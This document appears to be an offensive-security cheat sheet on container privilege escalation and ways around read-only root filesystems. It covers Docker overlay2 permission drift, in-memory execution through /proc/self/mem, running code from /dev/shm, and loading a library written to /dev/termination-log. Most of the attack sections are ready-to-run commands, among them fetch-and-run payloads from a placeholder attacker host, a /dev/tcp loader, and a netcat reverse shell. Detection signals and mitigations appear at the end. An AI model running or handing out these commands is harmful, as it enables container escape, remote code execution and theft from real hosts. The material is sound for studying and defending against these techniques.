# Container LPE and Hardening Bypass

Container hardening (`readOnlyRootFilesystem: true`, cap dropping, seccomp) reduces but doesn't eliminate exec. Bypass paths: Docker overlay2 perm drift `0701` exposes container fs layers to unprivileged host users → capability-enhanced binaries on host. In-memory/alternate-writable-path techniques (DDexec, `/dev/shm`, `/dev/termination-log` via dynamic linker) allow arb exec even w/ read-only rootfs.

## Indicators

- Docker overlay2 dirs `/var/lib/docker/overlay2/*/merged` w/ world-exec (`0701`) — `stat -c '%a %n' /var/lib/docker/overlay2/*/merged`
- Container images w/ Linux caps on binaries (`getcap -r /`) or SUID — common w/ `ping`, `tcpdump`, network utils
- `readOnlyRootFilesystem: true` containers w/ writable `/dev/shm`, `/dev/termination-log`, or `/proc/self/mem`
- K8s pods w/o `noexec` on `/dev/shm`
- Container images w/ `bash`, `dd`, `wget`, `curl` (needed for DDexec/DDsc.sh)

---

## Variant 1: Docker Overlay2 Permission Traversal → Host Capability Escalation

Docker stores container fs layers at `/var/lib/docker/overlay2/<layer-id>/`. Normally `0700`. `docker cp` or container commits can drift `merged/` to `0701` (world-exec). Any local host user traverses, finds binaries w/ Linux caps (set via `setcap`), executes on host.

```bash
stat -c '%a %n' /var/lib/docker/overlay2/*/merged 2>/dev/null
# Vulnerable: 701; Secure: 700

find /var/lib/docker/overlay2/ -maxdepth 2 -perm -o+x -type d 2>/dev/null

for dir in $(find /var/lib/docker/overlay2/ -maxdepth 2 -name "merged" -perm -o+x 2>/dev/null); do
  getcap -r "$dir" 2>/dev/null
done

# Capability exploitation map:
# CAP_DAC_OVERRIDE  → Read /etc/shadow, SSH keys, any protected file
# CAP_SYS_ADMIN     → Mount filesystems, access namespaces
# CAP_NET_RAW       → Sniff traffic, craft raw packets
# CAP_SETUID/SETGID → Change process UID/GID to gain root
# CAP_CHOWN         → Change ownership of arbitrary files

for dir in $(find /var/lib/docker/overlay2/ -maxdepth 2 -name "merged" -perm -o+x 2>/dev/null); do
  find "$dir" -perm -4000 -type f 2>/dev/null  # SUID binaries
done
```

---

## Variant 2: DDexec — Memory-Only Exec Bypassing readOnlyRootFilesystem

`/proc/self/mem` always writable by owning process (kernel guarantee, not removable by `readOnlyRootFilesystem`). DDexec: running process overwrites own memory w/ new ELF via `dd` → replaces self w/ payload in memory. No fs writes. Needs `bash` + `dd`.

```bash
# Download and pipe DDexec — in-memory payload
curl -s http://ATTACKER/payload | bash <(curl -s http://ATTACKER/ddexec.sh)

# /dev/tcp delivery without disk writes
bash -c 'exec 3<>/dev/tcp/ATTACKER/PORT; cat <&3 > /proc/self/fd/3; bash /proc/self/fd/3'

touch /tmp/test  # Returns: Read-only file system (confirms bypass needed)
```

---

## Variant 3: DDsc.sh — /dev/shm Exec on Writable tmpfs

`/dev/shm` = POSIX shared memory tmpfs, writable in most container configs incl. `readOnlyRootFilesystem: true`. Static binaries (`busybox`) → `/dev/shm`, chmod +x → run arb commands. Blocked by `noexec` on `/dev/shm`.

```bash
mount | grep -E 'tmpfs|devtmpfs'
ls -la /dev/shm/

wget -O /dev/shm/busybox http://ATTACKER/busybox
chmod +x /dev/shm/busybox
/dev/shm/busybox sh
/dev/shm/busybox nc ATTACKER PORT -e /bin/sh
```

---

## Variant 4: Dynamic Linker Abuse via /dev/termination-log

`/dev/termination-log` writable in K8s containers by default (kubelet reads pod termination msgs). Shared library (`.so`) written to `/dev/termination-log` → exec by invoking dynamic linker (`ld-musl` on Alpine, `ld-linux` on Debian), which lives on read-only (exec-allowed) fs.

Bypasses `noexec` on `/dev/shm` — linker legitimately exec on read-only fs; only argument path = writable termination log.

```bash
ls -la /dev/termination-log

wget -O /dev/termination-log http://ATTACKER/payload.so

# Alpine (musl libc):
/lib/ld-musl-x86_64.so.1 /dev/termination-log

# Debian/Ubuntu (glibc):
/lib64/ld-linux-x86-64.so.2 /dev/termination-log

ls /lib/ld-*  # Identify available linker variants
```

---

## Validation

```bash
touch /tmp/test 2>&1           # "Read-only file system" = readOnlyRootFilesystem active
mount | grep -E 'tmpfs|devtmpfs'
ls -la /dev/shm/
ls -la /dev/termination-log    # K8s default: writable
ls -la /proc/self/mem          # Always writable by self
which dd bash wget curl busybox
ls /lib/ld-*
stat -c '%a %n' /var/lib/docker/overlay2/*/merged 2>/dev/null  # Host: look for 701
```

Detection signals (Falco):
- Writes to `/proc/*/mem` (DDexec)
- Process exec from `/dev/shm` (DDsc.sh)
- Writes to `/dev/termination-log` (dynamic linker abuse)
- `ld-musl`/`ld-linux` executing non-standard paths
- Unexpected `getcap`/`find` on `/var/lib/docker/overlay2/`

---

## Key Takeaways

- `readOnlyRootFilesystem: true` = defense-in-depth, not exec prevention — `/proc/self/mem`, `/dev/shm`, `/dev/termination-log` remain writable in default K8s configs
- Docker overlay2 perm drift (`0701`) leaks container fs layers to host; images w/ caps/SUID for legit in-container use → host-level escalation via this path
- Dynamic linker technique hard to block — linker legitimately exec on read-only fs; only argument path writable; `noexec` on `/dev/shm` doesn't help
- Effective mitigation needs layers: distroless/scratch base images (no shell, `dd`, `wget`), restrictive seccomp, admission controllers blocking writes to `/dev/shm`/`/dev/termination-log`, runtime monitoring (Falco, Tetragon)
- Podman + rootless runtimes mitigate overlay2 traversal — daemon as non-root, layer dirs under user-owned paths inaccessible to other local users
